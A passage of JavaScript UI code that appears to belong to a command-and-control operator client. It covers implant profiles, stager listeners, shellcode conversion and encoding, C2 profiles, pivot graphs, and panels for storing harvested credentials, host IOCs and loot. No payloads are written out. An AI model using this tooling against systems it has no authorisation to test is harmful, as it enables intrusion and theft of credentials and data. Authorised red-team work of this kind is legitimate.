          const err = await App().ArmoryInstall(args[1]).then(() => null).catch(e => String(e));
          return appendServer(err ? `[!] ${err}` : `[+] ${args[1]} installed`, err ? 'err' : 'info');
        }
        if (sub === 'remove' || sub === 'rm') {
          if (!args[1]) return appendServer('usage: armory remove <name>', 'err');
          const err = await App().ArmoryRemove(args[1]).then(() => null).catch(e => String(e));
          return appendServer(err ? `[!] ${err}` : `[+] ${args[1]} removed`, err ? 'err' : 'info');
        }
        const pkgs = await App().ArmoryList().catch(e => { appendServer(`[!] ${e}`, 'err'); return null; });
        if (!pkgs) return;
        if (!pkgs.length) return appendServer('no armory packages available', 'info');
        let out = `${'NAME'.padEnd(28)}${'TYPE'.padEnd(11)}${'INSTALLED'.padEnd(11)}DESCRIPTION
`;
        pkgs.forEach(p => { out += `${(p.name||'').slice(0,27).padEnd(28)}${(p.kind||'').padEnd(11)}${(p.installed?'yes':'no').padEnd(11)}${(p.description||'').slice(0,50)}
`; });
        return appendServer(out.trimEnd(), 'info');
      }
      case 'restart-jobs': { if (!args.length) return appendServer('usage: restart-jobs <id> [id...]', 'err'); await App().RestartJobs(args.map(a => parseInt(a))); return appendServer(`[+] restarted jobs ${args.join(', ')}`, 'info'); }
      case 'ca': case 'certificate-authority': {
        const c = await App().ListCAInfo(); if (!c.length) return appendServer('no CA certificates', 'info');
        let o = 'CN                             TYPE            KEYALG     EXPIRES\n';
        c.forEach(x => o += `${(x.cn||'').slice(0,30).padEnd(31)}${(x.type||'').padEnd(16)}${(x.keyAlgorithm||'').padEnd(11)}${x.validExpiry||''}\n`);
        return appendServer(o.trimEnd(), 'info');
      }
      case 'monitor': {
        const sub = (args[0]||'list').toLowerCase();
        if (sub === 'start') { await App().StartMonitor(); return appendServer('[+] monitor started', 'info'); }
        if (sub === 'stop')  { await App().StopMonitor();  return appendServer('[+] monitor stopped', 'info'); }
        if (sub === 'add')   { if (args.length < 3) return appendServer('usage: monitor add <type> <apikey> [apipassword]', 'err'); await App().AddMonitorConfig(args[1], args[2], args[3]||''); return appendServer('[+] monitoring provider added', 'info'); }
        if (sub === 'del' || sub === 'rm') { if (!args[1]) return appendServer('usage: monitor del <id>', 'err'); await App().DelMonitorConfig(args[1]); return appendServer('[+] provider removed', 'info'); }
        const p = await App().ListMonitorConfig(); if (!p.length) return appendServer('no monitoring providers configured', 'info');
        return appendServer(p.map(x => `${(x.id||'').padEnd(16)} ${x.type}`).join('\n'), 'out');
      }
      case 'pivot-graph': case 'pivots': {
        const g = await App().GetPivotGraph(); if (!g.length) return appendServer('no pivots', 'info');
        return appendPivotGraph(g);
      }
      case 'wg-client-config': {
        const c = await App().GenerateWGClientConfig();
        return appendServer(`ClientIP:         ${c.clientIP}\nClientPrivateKey: ${c.clientPrivateKey}\nClientPubKey:     ${c.clientPubKey}\nServerPubKey:     ${c.serverPubKey}`, 'info');
      }
      case 'wg-unique-ip': { const ip = await App().GenerateUniqueWGIP(); return appendServer(`[+] unique WG IP: ${ip}`, 'info'); }
      case 'dll2shellcode': case 'srdi': {
        if (args.length < 2) return appendServer('usage: dll2shellcode <local.dll> <function> [args]', 'err');
        await languageSynced();
        const p = await App().ConvertDLLToShellcode(args[0], args[1], args.slice(2).join(' '));
        return appendServer(`[+] shellcode saved to ${p}`, 'info');
      }
      case 'shellcode-encode': {
        if (!args[0]) return appendServer('usage: shellcode-encode <local.bin> [arch=amd64] [iterations=1]', 'err');
        await languageSynced();
        const p = await App().EncodeShellcode(args[0], args[1]||'amd64', parseInt(args[2])||1);
        return appendServer(`[+] encoded shellcode saved to ${p}`, 'info');
      }
      case 'c2profile': {
        if (args[0] === 'edit') { if (!args[1]) return appendServer('usage: c2profile edit <name>', 'err'); openC2ProfileEditor(args[1]); return appendServer(`[*] editing HTTP C2 profile ${args[1]}`, 'info'); }
        if (args[0] === 'new')  { openC2ProfileEditor(); return appendServer('[*] new HTTP C2 profile editor opened', 'info'); }
        if (!args[0]) return appendServer('usage: c2profile <name> | edit <name> | new   (view/edit HTTP C2 profiles)', 'err');
        const j = await App().GetHTTPC2Profile(args[0]); return appendServer(j, 'out');
      }
      case 'website': {
        const sub = (args[0]||'').toLowerCase();
        if (sub === 'add') { if (args.length < 4) return appendServer('usage: website add <site> <web-path> <local-file>', 'err'); await App().AddWebsiteContent(args[1], args[2], args[3]); return appendServer('[+] content added', 'info'); }
        if (sub === 'update') { if (args.length < 4) return appendServer('usage: website update <site> <web-path> <local-file>', 'err'); await App().UpdateWebsiteContent(args[1], args[2], args[3]); return appendServer('[+] content updated', 'info'); }
        if (sub === 'rm')  { if (args.length < 3) return appendServer('usage: website rm <site> <web-path>', 'err'); await App().RemoveWebsiteContent(args[1], args[2]); return appendServer('[+] content removed', 'info'); }
        const w = await App().ListWebsites(); if (!w || !w.length) return appendServer('no websites', 'info');
        return appendServer(w.map(x => x.name).join('\n'), 'out');
      }
      case 'hosts': {
        if (args[0] === 'rm') { await App().DeleteHost(args[1]); return appendServer(`[+] host ${args[1]} removed`, 'info'); }
        if (args[0] === 'ioc-rm') { if (!args[1]) return appendServer('usage: hosts ioc-rm <ioc-id> [path] [filehash]', 'err'); await App().RemoveHostIOC(args[1], args[2]||'', args[3]||''); return appendServer('[+] host IOC removed', 'info'); }
        const h = await App().ListHosts(); if (!h.length) return appendServer('no hosts in the database', 'info');
        if (args[0] === 'iocs') {
          if (!args[1]) return appendServer('usage: hosts iocs <host-id>', 'err');
          const host = h.find(x => x.id === args[1] || x.id.startsWith(args[1]));
          if (!host) return appendServer(`no host matches ${args[1]}`, 'err');
          if (!host.iocs || !host.iocs.length) return appendServer('no IOCs tracked on host', 'info');
          return appendServer(host.iocs.map(ioc => `${ioc.id.slice(0,12)}  ${ioc.path}  ${ioc.fileHash}`).join('\n'), 'out', true);
        }
        let o = 'HOSTNAME             OS                             IOCS  UUID\n';
        h.forEach(x => o += `${(x.hostname||'').slice(0,20).padEnd(21)}${(x.os||'').slice(0,30).padEnd(31)}${String((x.iocs||[]).length).padEnd(6)}${(x.uuid||'').slice(0,12)}\n`);
        return appendServer(o.trimEnd(), 'info');
      }
      case 'creds': {
        if (args[0] === 'add') { if (args.length < 3) return appendServer('usage: creds add <username> <password>', 'err'); await App().AddCred(args[1], args[2], ''); return appendServer('[+] credential added', 'info'); }
        if (args[0] === 'rm') { await App().DeleteCred(args[1]); return appendServer(`[+] credential ${args[1]} removed`, 'info'); }
        if (args[0] === 'update') { if (args.length < 3) return appendServer('usage: creds update <id> <plaintext>', 'err'); const c = await App().GetCredential(args[1]); const plaintext = args.slice(2).join(' '); await App().UpdateCredential(c.id, c.username, plaintext, c.hash, true); return appendServer('[+] credential updated', 'info'); }
        if (args[0] === 'sniff') { if (!args[1]) return appendServer('usage: creds sniff <hash>', 'err'); const ht = await App().SniffCredHashType(args[1]); return appendServer(`hash type: ${ht}`, 'info'); }
        if (args[0] === 'get') { if (!args[1]) return appendServer('usage: creds get <id>', 'err'); const c = await App().GetCredential(args[1]); return appendServer(`ID:        ${c.id}\nUsername:  ${c.username}\nPlaintext: ${c.plaintext}\nHash:      ${c.hash}\nCracked:   ${c.cracked}`, 'info'); }
        const c = await App().ListCreds(); if (!c.length) return appendServer('no credentials stored', 'info');
        let o = 'USERNAME             PLAINTEXT / HASH\n';
        c.forEach(x => o += `${(x.username||'').slice(0,20).padEnd(21)}${x.plaintext || x.hash || ''}\n`);
        return appendServer(o.trimEnd(), 'info');
      }
      case 'regenerate': { if (!args[0]) return appendServer('usage: regenerate <build-name>', 'err'); await languageSynced(); const r = await App().RegenerateBuild(args[0]); return appendServer(r.error ? `[error] ${r.error}` : `[+] saved ${r.path} (${fmtSize(r.bytes)})`, r.error?'err':'info'); }
      case 'websites': {
        if (args[0] === 'rm') { await App().RemoveWebsite(args[1]); return appendServer(`[+] website ${args[1]} removed`, 'info'); }
        const w = await App().ListWebsites(); if (!w.length) return appendServer('no websites', 'info');
        return appendServer(w.map(x => `${(x.name||'').padEnd(20)} ${x.paths} path(s)`).join('\n'), 'info');
      }
      case 'canaries': {
        const c = await App().ListCanaries(); if (!c.length) return appendServer('no canaries', 'info');
        let o = 'DOMAIN                         IMPLANT              TRIGGERED  COUNT\n';
        c.forEach(x => o += `${(x.domain||'').slice(0,30).padEnd(31)}${(x.implantName||'').slice(0,20).padEnd(21)}${(x.triggered?'YES':'no').padEnd(11)}${x.count}\n`);
        return appendServer(o.trimEnd(), 'info');
      }
      case 'stager': {
        if (args.length < 3) return appendServer('usage: stager <host> <port> <profile>', 'err');
        const jid = await App().StartStagerListener(args[0], parseInt(args[1]), args[2]).catch(e => { appendServer(`[error] ${e}`, 'err'); return null; });
        if (jid !== null) return appendServer(`[+] TCP stager listener started on ${args[0]}:${args[1]} (job ${jid})`, 'info');
        return;
      }
      default: appendServer(`unknown server command: ${cmd}  (type 'help')`, 'err');
    }
  } catch (e) { appendServer('[error] ' + e, 'err'); }
}

function openEventsPanel() {
  const content = `<div style="display:flex;justify-content:flex-end;margin-bottom:8px"><button class="btn small" onclick="pinEvents()">Pin to console</button></div><div class="event-log" data-events-list style="max-height:64vh"></div>`;
  openViewPanel('_events', 'Event Log', content);
  renderEventsList();
}
// pinEvents docks a live Event Log panel into the bottom console area.
function pinEvents() {
  hideModal();
  const id = '_events_dock';
  if (openTabs[id]) { activateTab(id); return; }
  openTabs[id] = { kind: 'dock' };
  document.getElementById('empty-interact')?.remove();
  const tab = document.createElement('button'); tab.className = 'interact-tab'; tab.dataset.tid = id;
  tab.innerHTML = `<span>Event Log</span><span class="close-x" data-cid="${id}">x</span>`;
  tab.addEventListener('click', e => { if (e.target.dataset.cid) closeTab(e.target.dataset.cid); else activateTab(id); });
  document.getElementById('interact-tabs').appendChild(tab);
  const panel = document.createElement('div'); panel.className = 'interact-panel'; panel.id = `ip-${id}`;
  panel.innerHTML = `<div class="event-log" data-events-list style="flex:1"></div>`;
  document.getElementById('interact-panels').appendChild(panel);
  activateTab(id);
  renderEventsList();
}

async function openOperatorsPanel() {
  const ops = await App().ListOperators().catch(() => []);
  let rows = (ops||[]).map(o => `<div style="padding:4px 10px;font-size:12.5px;display:flex;gap:10px;border-bottom:1px solid var(--border)"><span style="color:${o.online?'var(--ok)':'var(--muted)'}">${o.online?'[online]':'[offline]'}</span><span data-no-i18n>${esc(o.name)}</span></div>`).join('');
  if (!rows) rows = '<div style="padding:10px;color:var(--muted)">No operators.</div>';
  openViewPanel('_operators', 'Operators', `<div style="overflow:auto;flex:1">${rows}</div>`);
}

function formatLootPreview(loot) {
  const title = `${loot.fileName || loot.name || loot.id} — ${loot.type || 'unknown'} — ${fmtSize(loot.size)}`;
  if (loot.binary) return `${title}\n<${loot.size} bytes of binary data — use Download to save it.>`;
  let text = `${title}\n\n${loot.text || ''}`;
  if (loot.truncated) text += '\n\n[preview truncated to 2 MiB — use Download for the complete file]';
  return text;
}

function openLootPanel() {
  openViewPanel('_loot', 'Loot', `<div style="overflow:auto;flex:1" id="loot-list"><div style="padding:10px;color:var(--muted)">Loading...</div></div><pre id="loot-preview" class="loot-preview" data-no-i18n hidden></pre>`);
  refreshLootList();
}

async function refreshLootList() {
  const el = document.getElementById('loot-list');
  if (!el) return;
  let loot;
  try { loot = await App().GetLoot(); }
  catch (e) { el.innerHTML = ''; const error = document.createElement('div'); error.style.cssText = 'padding:10px;color:var(--accent)'; error.textContent = String(e); el.appendChild(error); return; }
  if (!loot?.length) { el.innerHTML = '<div style="padding:10px;color:var(--muted)">No loot.</div>'; return; }
  el.innerHTML = '';
  loot.forEach(item => {
    const row = document.createElement('div');
    row.style.cssText = 'padding:5px 10px;font-size:12.5px;display:flex;gap:9px;align-items:center;border-bottom:1px solid var(--border)';
    const name = document.createElement('span');
    name.style.cssText = 'flex:1;overflow-wrap:anywhere';
    name.dataset.noI18n = '';
    name.textContent = item.name || '(unnamed)';
    const type = document.createElement('span');
    type.style.cssText = 'color:var(--muted);font-size:11px';
    type.dataset.noI18n = '';
    type.textContent = item.type || '';
    const id = document.createElement('span');
    id.style.cssText = 'color:var(--muted);font-family:var(--mono);font-size:10px';
    id.dataset.noI18n = '';
    id.textContent = (item.id || '').slice(0, 10);
    const fetchButton = document.createElement('button');
    fetchButton.className = 'btn small';
    fetchButton.type = 'button';
    fetchButton.textContent = 'Fetch';
    fetchButton.addEventListener('click', () => lootFetch(item.id));
    const renameButton = document.createElement('button');
    renameButton.className = 'btn small';
    renameButton.type = 'button';
    renameButton.textContent = 'Rename';
    renameButton.addEventListener('click', () => lootRename(item.id, item.name));
    const downloadButton = document.createElement('button');
    downloadButton.className = 'btn small';
    downloadButton.type = 'button';
    downloadButton.textContent = 'Download';
    downloadButton.addEventListener('click', () => lootDownload(item.id));
    const deleteButton = document.createElement('button');
    deleteButton.className = 'btn small danger';
    deleteButton.type = 'button';
    deleteButton.textContent = 'Delete';
    deleteButton.addEventListener('click', () => lootDelete(item.id, item.name));
    row.append(name, type, id, fetchButton, renameButton, downloadButton, deleteButton);
    el.appendChild(row);
  });
}

async function lootFetch(lootID) {
  const preview = document.getElementById('loot-preview');
  if (!preview) return;
  preview.hidden = false;
  preview.textContent = 'Loading...';
  try {
    preview.textContent = formatLootPreview(await App().FetchLoot(lootID));
  } catch (e) {
    preview.textContent = '[error] ' + e;
  }
}

async function lootRename(lootID, currentName) {
  const name = await uiPrompt('New loot name:', currentName || '', { title: 'Rename Loot', okLabel: 'Rename' });
  if (name === null) return;
  const trimmed = name.trim();
  if (!trimmed) { toast('err', 'Loot name cannot be empty'); return; }
  const err = await App().RenameLoot(lootID, trimmed).then(() => null).catch(e => String(e));
  if (err) { toast('err', err); return; }
  toast('ok', 'Loot renamed');
  const preview = document.getElementById('loot-preview');
  if (preview) preview.hidden = true;
  refreshLootList();
}

async function lootDelete(lootID, name) {
  const ok = await uiConfirm(`Delete loot ${name || lootID}?`, { title: 'Delete Loot', okLabel: 'Delete', danger: true });
  if (!ok) return;
  const err = await App().DeleteLoot(lootID).then(() => null).catch(e => String(e));
  if (err) { toast('err', err); return; }
  toast('ok', 'Loot deleted');
  const preview = document.getElementById('loot-preview');
  if (preview) preview.hidden = true;
  refreshLootList();
}

async function lootDownload(lootID) {
  await languageSynced();
  const r = await App().DownloadLoot(lootID).catch(e => ({ error: String(e) }));
  toast(r.error ? 'err' : 'ok', r.error ? `Loot download failed: ${r.error}` : `Saved to ${r.path}`);
}

// ── Creds panel ─────────────────────────────────────────────────────────────
function credentialFormError(username, plaintext, hash, cracked) {
  if (!String(username || '').trim()) return 'Username is required';
  if (!String(plaintext || '').trim() && !String(hash || '').trim()) return 'Plaintext or hash is required';
  if (cracked && !String(plaintext || '').trim()) return 'Cracked credentials require plaintext';
  return '';
}

function openCredsPanel() {
  const content = `<div class="panel" style="margin-bottom:12px">
    <h3 id="cred-form-title">Add Credential</h3>
    <form id="cred-form">
      <div class="gen-row">
        <div class="gen-field"><label>Username</label><input name="username" placeholder="user"/></div>
        <div class="gen-field"><label>Password / Plaintext</label><input name="plaintext" placeholder="P@ss"/></div>
        <div class="gen-field"><label>Hash (optional)</label><input name="hash" placeholder="NTLM/hash"/></div>
      </div>
      <div class="gen-row" style="align-items:center;gap:12px">
        <label id="cred-cracked-row" class="gen-toggle" for="cred-cracked" hidden><span><strong>Cracked</strong><small>Store that the plaintext for this hash is known.</small></span><input id="cred-cracked" name="cracked" type="checkbox" role="switch"/></label>
        <button id="cred-sniff-btn" class="btn small" type="button">Sniff hash</button>
        <span id="cred-hash-type" class="status-msg" role="status" aria-live="polite"></span>
      </div>
      <div class="gen-row"><button id="cred-cancel-btn" class="btn small" type="button" hidden>Cancel edit</button><button id="cred-submit-btn" type="submit" class="btn accent" style="margin-left:auto">Add</button></div>
      <div id="cred-msg" class="status-msg" role="status" aria-live="polite"></div>
    </form></div>
    <div style="overflow:auto;flex:1" id="creds-list"><div style="padding:10px;color:var(--muted)">Loading...</div></div>`;
  openViewPanel('_creds', 'Credentials', content);
  const form = document.getElementById('cred-form');
  const title = document.getElementById('cred-form-title');
  const msg = document.getElementById('cred-msg');
  const sniffBtn = document.getElementById('cred-sniff-btn');
  const hashType = document.getElementById('cred-hash-type');
  const crackedRow = document.getElementById('cred-cracked-row');
  const cancelBtn = document.getElementById('cred-cancel-btn');
  const submitBtn = document.getElementById('cred-submit-btn');
  let editingID = null;

  function setMessage(text, kind = '') {
    msg.textContent = text || '';
    msg.className = 'status-msg' + (kind ? ' ' + kind : '');
  }
  function resetForm() {
    editingID = null;
    form.reset();
    form.elements.cracked.checked = false;
    title.textContent = 'Add Credential';
    crackedRow.hidden = true;
    cancelBtn.hidden = true;
    submitBtn.textContent = 'Add';
    hashType.textContent = '';
    hashType.className = 'status-msg';
    setMessage('');
  }
  function beginEdit(credential) {
    editingID = credential.id;
    form.elements.username.value = credential.username || '';
    form.elements.plaintext.value = credential.plaintext || '';
    form.elements.hash.value = credential.hash || '';
    form.elements.cracked.checked = !!credential.cracked;
    title.textContent = 'Edit Credential';
    crackedRow.hidden = false;
    cancelBtn.hidden = false;
    submitBtn.textContent = 'Save changes';
    hashType.textContent = '';
    hashType.className = 'status-msg';
    setMessage(`Editing ${credential.username || credential.id}`, 'ok');
    form.elements.username.focus();
  }
  async function loadAndEdit(id) {
    try {
      beginEdit(await App().GetCredential(id));
    } catch (e) {
      setMessage(String(e), 'err');
    }
  }
  async function refreshList() {
    const list = document.getElementById('creds-list');
    if (!list) return;
    let credentials;
    try { credentials = await App().ListCreds(); }
    catch (e) { list.innerHTML = ''; setMessage(String(e), 'err'); return; }
    if (!credentials || !credentials.length) {
      list.innerHTML = '<div style="padding:10px;color:var(--muted)">No credentials stored.</div>';
      return;
    }
    list.innerHTML = '';
    credentials.forEach(credential => {
      const row = document.createElement('div');
      row.style.cssText = 'padding:6px 10px;font-size:12.5px;display:flex;gap:12px;align-items:center;border-bottom:1px solid var(--border)';
      const user = document.createElement('span');
      user.style.cssText = 'flex:1;color:var(--info);overflow-wrap:anywhere';
      user.dataset.noI18n = '';
      user.textContent = credential.username || '(no username)';
      const secret = document.createElement('span');
      secret.style.cssText = 'flex:2;font-family:var(--mono);overflow-wrap:anywhere';
      secret.dataset.noI18n = '';
      secret.textContent = credential.plaintext || credential.hash || '(empty)';
      secret.title = credential.plaintext && credential.hash ? `hash: ${credential.hash}` : '';
      const state = document.createElement('span');
      state.textContent = credential.cracked ? 'cracked' : '';
      state.style.cssText = 'color:var(--ok);font-size:11px';
      const edit = document.createElement('button');
      edit.className = 'btn small';
      edit.type = 'button';
      edit.textContent = 'Edit';
      edit.addEventListener('click', () => loadAndEdit(credential.id));
      const del = document.createElement('button');
      del.className = 'btn small danger';
      del.type = 'button';
      del.textContent = 'Del';
      del.addEventListener('click', async () => {
        const ok = await uiConfirm(`Delete credential ${credential.username || credential.id}?`, { title: 'Delete Credential', okLabel: 'Delete', danger: true });
        if (!ok) return;
        try {
          await App().DeleteCred(credential.id);
          if (editingID === credential.id) resetForm();
          await refreshList();
          setMessage('Credential deleted', 'ok');
        } catch (e) {
          setMessage(String(e), 'err');
        }
      });
      row.append(user, secret, state, edit, del);
      list.appendChild(row);
    });
  }

  form.addEventListener('submit', async event => {
    event.preventDefault();
    const username = form.elements.username.value.trim();
    const plaintext = form.elements.plaintext.value;
    const hash = form.elements.hash.value.trim();
    const cracked = form.elements.cracked.checked;
    const error = credentialFormError(username, plaintext, hash, cracked);
    if (error) return setMessage(error, 'err');
    setMessage(editingID ? 'Saving…' : 'Adding…');
    submitBtn.disabled = true;
    try {
      const wasEditing = !!editingID;
      if (wasEditing) await App().UpdateCredential(editingID, username, plaintext, hash, cracked);
      else await App().AddCred(username, plaintext, hash);
      resetForm();
      setMessage(wasEditing ? 'Credential updated' : 'Credential added', 'ok');
      await refreshList();
    } catch (e) {
      setMessage(String(e), 'err');
    } finally {
      submitBtn.disabled = false;
    }
  });

  sniffBtn.addEventListener('click', async () => {
    const hash = form.elements.hash.value.trim();
    hashType.className = 'status-msg';
    if (!hash) {
      hashType.textContent = 'Enter a hash first';
      hashType.classList.add('err');
      return;
    }
    sniffBtn.disabled = true;
    hashType.textContent = 'Sniffing…';
    try {
      const type = await App().SniffCredHashType(hash);
      hashType.textContent = `Hash type: ${type}`;
      hashType.classList.add('ok');
    } catch (e) {
      hashType.textContent = String(e);
      hashType.classList.add('err');
    } finally {
      sniffBtn.disabled = false;
    }
  });
  form.elements.hash.addEventListener('input', () => {
    hashType.textContent = '';
    hashType.className = 'status-msg';
  });
  cancelBtn.addEventListener('click', resetForm);
  resetForm();
  refreshList();
}

// ── Hosts panel ─────────────────────────────────────────────────────────────
function openHostsPanel() {
  openViewPanel('_hosts', 'Hosts', `<div style="overflow:auto;flex:1" id="hosts-list"><div style="padding:10px;color:var(--muted)">Loading...</div></div>`);
  refreshHostsList();
}

async function refreshHostsList() {
  const el = document.getElementById('hosts-list');
  if (!el) return;
  let hosts;
  try { hosts = await App().ListHosts(); }
  catch (e) { el.innerHTML = ''; const error = document.createElement('div'); error.style.cssText = 'padding:10px;color:var(--accent)'; error.textContent = String(e); el.appendChild(error); return; }
  if (!hosts?.length) { el.innerHTML = '<div style="padding:10px;color:var(--muted)">No hosts in the database.</div>'; return; }
  el.innerHTML = '';
  hosts.forEach(host => {
    let iocs = (host.iocs || []).map(ioc => ({ ...ioc }));
    const entry = document.createElement('div');
    entry.style.cssText = 'border-bottom:1px solid var(--border)';
    const row = document.createElement('div');
    row.style.cssText = 'padding:6px 10px;font-size:12.5px;display:flex;gap:10px;align-items:center;flex-wrap:wrap';
    const name = document.createElement('span');
    name.style.cssText = 'flex:1;min-width:140px;color:var(--info);overflow-wrap:anywhere';
    name.dataset.noI18n = '';
    name.textContent = host.hostname || '(no hostname)';
    const os = document.createElement('span');
    os.style.cssText = 'flex:1;min-width:100px;color:var(--muted)';
    os.dataset.noI18n = '';
    os.textContent = host.os || '';
    const uuid = document.createElement('span');
    uuid.style.cssText = 'color:var(--muted);font-family:var(--mono);font-size:10px';
    uuid.dataset.noI18n = '';
    uuid.textContent = (host.uuid || '').slice(0, 8);
    const firstSeen = document.createElement('span');
    firstSeen.style.cssText = 'color:var(--muted);font-size:10px';
    firstSeen.dataset.noI18n = '';
    firstSeen.textContent = host.firstSeen || '';
    const iocButton = document.createElement('button');
    iocButton.className = 'btn small';
    iocButton.type = 'button';
    const updateIOCCount = () => { iocButton.textContent = `IOCs (${iocs.length})`; };
    updateIOCCount();
    const deleteButton = document.createElement('button');
    deleteButton.className = 'btn small danger';
    deleteButton.type = 'button';
    deleteButton.textContent = 'Delete';
    const detail = document.createElement('div');
    detail.style.cssText = 'padding:0 10px 8px 22px;display:none';
    const renderDetail = () => {
      detail.innerHTML = '';
      if (!iocs.length) {
        const empty = document.createElement('div');
        empty.style.cssText = 'padding:6px 0;color:var(--muted);font-size:11px';
        empty.textContent = 'No IOCs tracked on host';
        detail.appendChild(empty);
        return;
      }
      const header = document.createElement('div');
      header.style.cssText = 'display:flex;gap:10px;color:var(--cyan);font-size:10px;font-weight:700;padding:5px 0;text-transform:uppercase;letter-spacing:.4px';
      header.textContent = 'Path — SHA-256';
      detail.appendChild(header);
      iocs.forEach(ioc => {
        const iocRow = document.createElement('div');
        iocRow.style.cssText = 'display:flex;gap:10px;align-items:center;padding:4px 0;border-top:1px solid rgba(42,46,59,.5);font-size:11px';
        const path = document.createElement('span');
        path.style.cssText = 'flex:1;min-width:0;font-family:var(--mono);overflow-wrap:anywhere';
        path.dataset.noI18n = '';
        path.textContent = ioc.path || '';
        const hash = document.createElement('span');
        hash.style.cssText = 'flex:1;min-width:0;color:var(--muted);font-family:var(--mono);overflow-wrap:anywhere';
        hash.dataset.noI18n = '';
        hash.textContent = ioc.fileHash || '';
        const remove = document.createElement('button');
        remove.className = 'btn small danger';
        remove.type = 'button';
        remove.textContent = 'Remove';
        remove.addEventListener('click', async () => {
          const ok = await uiConfirm(`Remove IOC from ${host.hostname || host.id}?`, { title: 'Remove IOC', okLabel: 'Remove', danger: true });
          if (!ok) return;
          const err = await App().RemoveHostIOC(ioc.id, ioc.path, ioc.fileHash).then(() => null).catch(e => String(e));
          if (err) { toast('err', err); return; }
          iocs = iocs.filter(item => item.id !== ioc.id);
          updateIOCCount();
          renderDetail();
          toast('ok', 'IOC removed');
        });
        iocRow.append(path, hash, remove);
        detail.appendChild(iocRow);
      });
    };
    iocButton.addEventListener('click', () => {
      renderDetail();
      detail.style.display = detail.style.display === 'none' ? 'block' : 'none';
    });
    deleteButton.addEventListener('click', async () => {
      const ok = await uiConfirm(`Delete host ${host.hostname || host.id}?`, { title: 'Delete Host', okLabel: 'Delete', danger: true });
      if (!ok) return;
      const err = await App().DeleteHost(host.id).then(() => null).catch(e => String(e));
      if (err) { toast('err', err); return; }
      toast('ok', 'Host deleted');
      refreshHostsList();
    });
    row.append(name, os, uuid, firstSeen, iocButton, deleteButton);
    entry.append(row, detail);
    el.appendChild(entry);
  });
}

function openBuildsPanel() {
  return window.BuildsUI.open();
}
async function buildRegen(name) {
  await languageSynced();
  const r = await App().RegenerateBuild(name).catch(e => ({ error: String(e) }));
  toast(r.error ? 'err' : 'ok', r.error ? `Regenerate failed: ${r.error}` : `Saved to ${r.path}`);
}

function profilesContent() {
  return `<div class="gen-page profiles-page">
    <div class="gen-content"><div class="gen-stack">
      <div class="gen-heading">
        <div><div class="gen-eyebrow">Saved configurations</div><h1>Profiles</h1><p>Reuse complete implant settings created from the Generate workspace.</p></div>
        <div class="profiles-heading-actions"><button class="btn small" type="button" onclick="pinProfiles()">📌 Pin to console</button><button class="btn small accent" type="button" onclick="openGeneratePanel()">Open Generate</button></div>
      </div>
      <section class="gen-card" aria-labelledby="prof-saved-title">
        <div class="gen-card-head"><span class="gen-section-icon">▤</span><div><h2 id="prof-saved-title">Saved profiles</h2><p>Create a profile from Generate, then reuse it for future builds, staging and deployment.</p></div></div>
        <div class="profiles-note"><strong>Create a profile:</strong> configure the implant in Generate, enter a <em>Reusable profile name</em> in the footer, then choose <em>Save profile</em>.</div>
        <div class="profiles-list" data-profiles-list><div class="profiles-empty">Loading profiles…</div></div>
      </section>
    </div></div>
  </div>`;
}
function openProfilesPanel() {
  openViewPanel('_profiles', 'Profiles', profilesContent());
  refreshProfilesList();
}
async function refreshProfilesList() {
  const targets = document.querySelectorAll('[data-profiles-list]');
  if (!targets.length) return;
  const profs = await App().ListImplantProfiles().catch(() => []);
  targets.forEach(el => {
    el.innerHTML = '';
    if (!profs?.length) {
      el.innerHTML = '<div class="profiles-empty">No saved profiles yet — create one from Generate.</div>';
      return;
    }
    profs.forEach(profile => {
      const row = document.createElement('div');
      row.className = 'profile-row';
      row.innerHTML = `<div class="profile-main"><strong data-no-i18n>${esc(profile.name)}</strong><small data-no-i18n>${esc(profile.goos)}/${esc(profile.goarch)} · ${esc(profile.format)}</small></div><span class="profile-mode" data-no-i18n>${profile.beacon ? 'BEACON' : 'SESSION'}</span><code class="profile-c2" data-no-i18n>${esc(profile.c2Url||'—')}</code>`;
      const actions = document.createElement('div'); actions.className = 'profile-actions';
      const generate = document.createElement('button');
      generate.className = 'btn small';
      generate.textContent = 'Generate';
      generate.addEventListener('click', () => genFromProfile(profile));
      const remove = document.createElement('button');
      remove.className = 'btn small danger';
      remove.textContent = 'Del';
      remove.addEventListener('click', async () => {
        await App().DeleteImplantProfile(profile.name);
        refreshProfilesList();
      });
      actions.append(generate, remove);
      row.appendChild(actions);
      el.appendChild(row);
    });
  });
}
// pinProfiles docks a live profiles list into the bottom console.
function pinProfiles() {
  hideModal();
  const id = '_profiles_dock';
  if (openTabs[id]) { activateTab(id); return; }
  openTabs[id] = { kind: 'dock' };
  document.getElementById('empty-interact')?.remove();
  const tab = document.createElement('button'); tab.className = 'interact-tab'; tab.dataset.tid = id;
  tab.innerHTML = `<span>📦 Profiles</span><span class="close-x" data-cid="${id}">x</span>`;
  tab.addEventListener('click', e => { if (e.target.dataset.cid) closeTab(e.target.dataset.cid); else activateTab(id); });
  document.getElementById('interact-tabs').appendChild(tab);
  const panel = document.createElement('div'); panel.className = 'interact-panel'; panel.id = `ip-${id}`;
  panel.innerHTML = `<div style="overflow:auto;flex:1" data-profiles-list></div>`;
  document.getElementById('interact-panels').appendChild(panel);
  activateTab(id);
  refreshProfilesList();
}
// genFromProfile pre-fills the complete Generate form from a saved profile.
function genFromProfile(p) {
  closeTab('_generate');
  openGeneratePanel(p);
}

function openListenersPanel() {
  return window.ListenersUI.open();
}

function openWebsitesPanel() {
  return window.WebsitesUI.open();
}

function openExtensionsPanel() {
  return window.ExtensionsUI.open();
}

function openGeneratePanel(prefill) {
  return window.GenerateUI.open(prefill);
}
// ── Command palette (Ctrl+K) ─────────────────────────────────────────────────
let paletteItems = [], paletteSel = 0;
document.addEventListener('keydown', e => {
  if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'k') { e.preventDefault(); openPalette(); }
});
function openPalette() {
  if (document.getElementById('app-shell').classList.contains('hidden')) return; // not connected
  const ov = document.getElementById('palette-overlay');
  ov.classList.remove('hidden');
  const inp = document.getElementById('palette-input');
  inp.value = ''; buildPalette('');
  setTimeout(() => inp.focus(), 20);
}
function closePalette() { document.getElementById('palette-overlay').classList.add('hidden'); }
function buildPalette(q) {
  q = q.toLowerCase();
  const panels = [
    { id:'sessions', label:'Sessions' }, { id:'beacons', label:'Beacons' },
    { id:'listeners', label:'Listeners' }, { id:'websites', label:'Websites' }, { id:'generate', label:'Generate' },
    { id:'builds', label:'Builds' }, { id:'profiles', label:'Profiles' },
    { id:'events', label:'Event Log' }, { id:'loot', label:'Loot' },
    { id:'operators', label:'Operators' }, { id:'extensions', label:'Extensions' },
  ];
  const items = [];
